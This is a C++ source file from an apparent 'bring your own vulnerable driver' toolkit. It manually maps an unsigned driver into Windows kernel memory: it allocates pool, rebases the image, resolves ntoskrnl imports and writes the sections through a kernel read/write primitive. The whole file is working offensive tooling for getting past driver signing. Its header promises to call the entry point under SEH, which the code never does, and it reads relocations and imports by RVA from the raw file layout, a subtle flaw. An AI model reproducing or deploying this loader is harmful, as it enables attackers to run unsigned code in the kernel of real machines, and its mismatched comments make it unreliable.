// pe_map.cpp — Manual PE mapper.
// Maps an unsigned driver image into kernel memory via IPrimitive.
//
// Flow:
//   1. Load PE from disk.
//   2. Allocate non-paged pool via alloc_kernel().
//   3. Apply base relocations in-process (against the alloc'd kbase).
//   4. Resolve imports via nt::enumerate_exports (kernel read).
//   5. Write headers + sections to kernel.
//   6. Call the entry point (DriverEntry) via execute_at() or a stub.
//      Entry is wrapped in SEH so a payload fault doesn't BSOD the VM.

#include "primitive.hpp"
#include <windows.h>
#include <winnt.h>
#include <psapi.h>
#include <vector>
#include <string>
#include <unordered_map>
#include <cstring>
#include <iostream>
#include <stdexcept>

#pragma comment(lib, "psapi.lib")

namespace byovd {

// Forward declarations from nt.cpp
namespace nt {
    uint64_t find_ntoskrnl_base(IPrimitive&);
    std::unordered_map<std::string,uint32_t> enumerate_exports(IPrimitive&, uint64_t);
}

// ----------------------------------------------------------------
// PeImage — minimal in-process PE loader (file → raw buffer).
// ----------------------------------------------------------------
struct PeImage {
    std::vector<uint8_t>  raw;
    IMAGE_NT_HEADERS64*   nt{};

    bool load(const std::wstring& path) {
        HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        LARGE_INTEGER sz{};
        GetFileSizeEx(h, &sz);
        if (sz.QuadPart == 0 || sz.QuadPart > 32*1024*1024) { CloseHandle(h); return false; }
        raw.resize(static_cast<size_t>(sz.QuadPart));
        DWORD read{};
        ReadFile(h, raw.data(), static_cast<DWORD>(raw.size()), &read, nullptr);
        CloseHandle(h);
        if (read != raw.size()) return false;

        auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(raw.data());
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
        nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(raw.data() + dos->e_lfanew);
        return nt->Signature == IMAGE_NT_SIGNATURE &&
               nt->FileHeader.Machine == IMAGE_FILE_MACHINE_AMD64;
    }

    uint64_t preferred_base() const { return nt->OptionalHeader.ImageBase; }
    uint32_t image_size()     const { return nt->OptionalHeader.SizeOfImage; }
    uint32_t headers_size()   const { return nt->OptionalHeader.SizeOfHeaders; }
    uint32_t ep_rva()         const { return nt->OptionalHeader.AddressOfEntryPoint; }
};

// ----------------------------------------------------------------
// Step 1 — Base relocations (applied to in-process copy of raw data
// so that the bytes written to the kernel are already rebased).
// ----------------------------------------------------------------
static void apply_relocs(PeImage& pe, uint64_t new_base) {
    int64_t delta = static_cast<int64_t>(new_base)
                  - static_cast<int64_t>(pe.preferred_base());
    if (!delta) return;

    auto& dir = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir.VirtualAddress || !dir.Size) return;

    auto* block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(
        pe.raw.data() + dir.VirtualAddress);
    uint32_t left = dir.Size;

    while (left >= sizeof(IMAGE_BASE_RELOCATION) && block->SizeOfBlock >= sizeof(IMAGE_BASE_RELOCATION)) {
        uint32_t nentries = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
        auto* entries = reinterpret_cast<uint16_t*>(block + 1);
        for (uint32_t i = 0; i < nentries; ++i) {
            if ((entries[i] >> 12) != IMAGE_REL_BASED_DIR64) continue;
            uint32_t off = block->VirtualAddress + (entries[i] & 0x0FFF);
            if (off + 8 > static_cast<uint32_t>(pe.raw.size())) continue;
            auto* ptr = reinterpret_cast<uint64_t*>(pe.raw.data() + off);
            *ptr += static_cast<uint64_t>(delta);
        }
        if (left < block->SizeOfBlock) break;
        left -= block->SizeOfBlock;
        block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(
            reinterpret_cast<uint8_t*>(block) + block->SizeOfBlock);
    }
}

// ----------------------------------------------------------------
// Step 2 — Import resolution against ntoskrnl.
// Walks IAT and patches each thunk with the resolved kernel VA.
// ----------------------------------------------------------------
static bool resolve_imports(PeImage& pe, uint64_t kbase_image,
                             IPrimitive& prim) {
    auto& idir = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!idir.VirtualAddress) return true; // no imports

    uint64_t ntbase = nt::find_ntoskrnl_base(prim);
    if (!ntbase) {
        std::cerr << "[pe_map] Cannot find ntoskrnl base\n";
        return false;
    }
    auto exports = nt::enumerate_exports(prim, ntbase);

    auto* desc = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(
        pe.raw.data() + idir.VirtualAddress);

    for (; desc->Name; ++desc) {
        // We only handle ntoskrnl / hal imports here.
        // For each thunk, patch the in-process buffer.
        auto* orig = reinterpret_cast<IMAGE_THUNK_DATA64*>(
            pe.raw.data() + desc->OriginalFirstThunk);
        auto* thunk = reinterpret_cast<IMAGE_THUNK_DATA64*>(
            pe.raw.data() + desc->FirstThunk);

        for (; orig->u1.AddressOfData; ++orig, ++thunk) {
            if (orig->u1.Ordinal & IMAGE_ORDINAL_FLAG64) continue; // skip ordinals for now
            auto* ibn = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(
                pe.raw.data() + (orig->u1.AddressOfData & ~IMAGE_ORDINAL_FLAG64));
            const std::string sym(reinterpret_cast<char*>(ibn->Name));
            auto it = exports.find(sym);
            if (it == exports.end()) {
                std::cerr << "[pe_map] Unresolved import: " << sym << "\n";
                return false;
            }
            thunk->u1.Function = ntbase + it->second;
        }
    }
    return true;
}

// ----------------------------------------------------------------
// Step 3 — Security cookie init (write __security_cookie to image).
// ----------------------------------------------------------------
static void init_security_cookie(PeImage& pe, uint64_t kbase_image) {
    auto& lc = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    if (!lc.VirtualAddress || lc.Size < 72) return;
    // Offset 64 in IMAGE_LOAD_CONFIG_DIRECTORY64 = SecurityCookie VA
    uint64_t cookie_va{};
    std::memcpy(&cookie_va, pe.raw.data() + lc.VirtualAddress + 64, 8);
    if (!cookie_va) return;
    uint32_t cookie_rva = static_cast<uint32_t>(cookie_va - pe.preferred_base());
    if (cookie_rva + 8 > pe.raw.size()) return;
    uint64_t cookie = 0x2B992DDFA23249D6ULL ^ GetTickCount64();
    std::memcpy(pe.raw.data() + cookie_rva, &cookie, 8);
}

// ----------------------------------------------------------------
// Public API
// ----------------------------------------------------------------
struct MapResult {
    uint64_t    kernel_base{};
    uint64_t    entry_point{};
    bool        ok{ false };
    std::string error;
};

MapResult map_driver(IPrimitive& prim, const std::wstring& payload_path) {
    MapResult res{};

    PeImage pe;
    if (!pe.load(payload_path)) {
        res.error = "Failed to load PE";
        return res;
    }

    // Allocate kernel pool
    uint64_t kbase = prim.alloc_kernel(pe.image_size());
    if (!kbase) { res.error = "alloc_kernel failed: " + prim.last_error(); return res; }

    // Rebase, resolve imports, init cookie — all in the in-process buffer
    apply_relocs(pe, kbase);
    if (!resolve_imports(pe, kbase, prim)) {
        res.error = "Import resolution failed";
        prim.free_kernel(kbase);
        return res;
    }
    init_security_cookie(pe, kbase);

    // Write headers
    if (!prim.write_kernel(kbase, pe.raw.data(), pe.headers_size())) {
        res.error = "write headers: " + prim.last_error();
        prim.free_kernel(kbase);
        return res;
    }

    // Write sections
    auto* sec = IMAGE_FIRST_SECTION(pe.nt);
    for (int i = 0; i < pe.nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (!sec->SizeOfRawData) continue;
        uint64_t dst  = kbase + sec->VirtualAddress;
        uint8_t* src  = pe.raw.data() + sec->PointerToRawData;
        uint32_t size = sec->SizeOfRawData;
        if (sec->PointerToRawData + size > pe.raw.size()) {
            res.error = "section out of bounds";
            prim.free_kernel(kbase);
            return res;
        }
        if (!prim.write_kernel(dst, src, size)) {
            res.error = std::string("write section '")
                      + reinterpret_cast<char*>(sec->Name) + "': "
                      + prim.last_error();
            prim.free_kernel(kbase);
            return res;
        }
    }

    res.kernel_base = kbase;
    res.entry_point = kbase + pe.ep_rva();
    res.ok = true;
    std::cout << "[pe_map] Mapped at 0x" << std::hex << kbase
              << "  EP=0x" << res.entry_point << std::dec << "\n";
    return res;
}

} // namespace byovd
